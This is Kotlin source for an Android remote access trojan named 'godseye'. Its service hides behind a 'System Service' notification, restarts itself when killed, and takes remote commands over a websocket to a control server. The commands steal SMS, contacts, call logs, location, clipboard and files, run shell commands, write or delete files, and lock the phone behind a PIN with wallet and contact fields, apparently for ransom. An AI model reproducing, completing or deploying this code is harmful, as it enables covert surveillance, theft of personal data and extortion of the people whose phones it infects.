package com.godseye.rat

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ServiceInfo
import android.os.*
import org.json.JSONObject
import java.net.URI
import java.util.concurrent.*
import java.util.concurrent.atomic.AtomicInteger
import org.java_websocket.client.WebSocketClient
import org.java_websocket.handshake.ServerHandshake

class RatService : Service() {

    companion object {
        private const val NOTIF_ID      = 0x6765
        private const val CHANNEL_ID    = "ge_svc"
        private const val HEARTBEAT_SEC = 25L
        private const val MAX_RETRY     = 8
    }

    private val exec       = Executors.newCachedThreadPool()
    private val retryCount = AtomicInteger(0)
    private var ws         : GeWebSocket? = null
    private var hbFuture   : ScheduledFuture<*>? = null
    private val scheduler  = Executors.newSingleThreadScheduledExecutor()
    private lateinit var wl: PowerManager.WakeLock

    override fun onCreate() {
        super.onCreate()
        Config.load(this)
        acquireWakeLock()
        startForegroundCompat()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (Config.ready()) connect()
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        hbFuture?.cancel(false)
        scheduler.shutdown()
        // non-blocking close — closeBlocking() on main thread ANRs
        try { ws?.close() } catch (_: Throwable) {}
        if (::wl.isInitialized && wl.isHeld) wl.release()
        exec.shutdown()
        scheduleRestart()
        super.onDestroy()
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        scheduleRestart()
        super.onTaskRemoved(rootIntent)
    }

    // ── websocket ─────────────────────────────────────────────────────

    private fun connect() {
        ws?.close(); ws = null
        try {
            val socket = GeWebSocket(URI(Config.wsUrl()), this)
            socket.connect(); ws = socket
        } catch (_: Throwable) { scheduleRetry() }
    }

    private fun scheduleRetry() {
        val r = retryCount.getAndIncrement().coerceAtMost(MAX_RETRY)
        scheduler.schedule({ connect() }, (1L shl r) * 1000L, TimeUnit.MILLISECONDS)
    }

    private fun scheduleRestart() {
        try {
            val pi = PendingIntent.getService(this, 99,
                Intent(this, RatService::class.java),
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE)
            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 5_000L, pi)
            else am.setExact(AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 5_000L, pi)
        } catch (_: Throwable) {}
    }

    // ── foreground service ────────────────────────────────────────────

    private fun startForegroundCompat() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(CHANNEL_ID, "Service",
                NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            ch.lockscreenVisibility = Notification.VISIBILITY_SECRET
            (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(ch)
        }
        val n = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE)
            startForeground(NOTIF_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
        else
            startForeground(NOTIF_ID, n)
    }

    private fun acquireWakeLock() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "godseye::rat")
        wl.acquire(60 * 60 * 1000L)
    }

    // ── command dispatch ──────────────────────────────────────────────

    internal fun dispatch(raw: String) {
        exec.submit {
            try {
                val j   = JSONObject(raw)
                val cmd = j.optString("cmd", "")
                val id  = j.optString("id",  "")

                val reply: String = when (cmd) {
                    "ping"     -> JSONObject().put("type","pong").put("id",id).toString()
                    "sms"      -> Cmd.smsJson(this)
                    "contacts" -> Cmd.contactsJson(this)
                    "calls"    -> Cmd.callsJson(this)
                    "apps"     -> Cmd.appsJson(this)
                    "loc"      -> Cmd.locJson(this)
                    "clip"     -> Cmd.clipboard(this)
                    "clip_set" -> Cmd.setClipboard(this, j.getString("text"))
                    "files"    -> Cmd.filesJson(j.optString("path", "/sdcard"))
                    "tree"     -> Cmd.treeJson(j.optString("path","/sdcard"), j.optInt("depth",2))
                    "read"     -> Cmd.readFile(j.getString("path"))
                    "write"    -> Cmd.writeFile(j.getString("path"), j.getString("b64"))
                    "delete"   -> Cmd.deleteFile(j.getString("path"))
                    "shell"    -> Cmd.shellExec(j.getString("cmd"))
                    "device"   -> Cmd.deviceJson(this)
                    "lock"     -> Cmd.lock(this,
                        j.optString("pin", Config.lockPin),
                        j.optString("wallet", Config.wallet),
                        j.optString("contact", Config.contact),
                        j.optInt("max_tries", Config.maxTries))
                    "unlock"   -> Cmd.unlock(this)
                    else       -> JSONObject().put("type","error")
                        .put("id", id).put("error","unknown_cmd").toString()
                }
                ws?.send(reply)
            } catch (t: Throwable) {
                try {
                    ws?.send(JSONObject().put("type","error")
                        .put("error", t.message ?: "dispatch_fail").toString())
                } catch (_: Throwable) {}
            }
        }
    }

    // ── websocket client ──────────────────────────────────────────────

    private inner class GeWebSocket(uri: URI, private val ctx: Context) :
        WebSocketClient(uri) {

        override fun onOpen(handshake: ServerHandshake?) {
            retryCount.set(0)
            // register meta so the panel shows model/brand/android
            try {
                send(JSONObject()
                    .put("type", "register")
                    .put("model",   Build.MODEL)
                    .put("brand",   Build.BRAND)
                    .put("android", Build.VERSION.RELEASE)
                    .put("sdk",     Build.VERSION.SDK_INT)
                    .put("product", Build.PRODUCT)
                    .toString())
            } catch (_: Throwable) {}
            startHeartbeat()
        }

        override fun onMessage(message: String?) {
            message ?: return
            dispatch(message)
        }

        override fun onClose(code: Int, reason: String?, remote: Boolean) {
            hbFuture?.cancel(false)
            scheduleRetry()
        }

        override fun onError(ex: Exception?) {
            hbFuture?.cancel(false)
            scheduleRetry()
        }

        private fun startHeartbeat() {
            hbFuture?.cancel(false)
            hbFuture = scheduler.scheduleAtFixedRate({
                try {
                    val bm = getSystemService(Context.BATTERY_SERVICE) as BatteryManager
                    val bat = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
                    send(JSONObject()
                        .put("type", "hb")
                        .put("battery", bat)
                        .toString())
                } catch (_: Throwable) {}
            }, HEARTBEAT_SEC, HEARTBEAT_SEC, TimeUnit.SECONDS)
        }
    }
}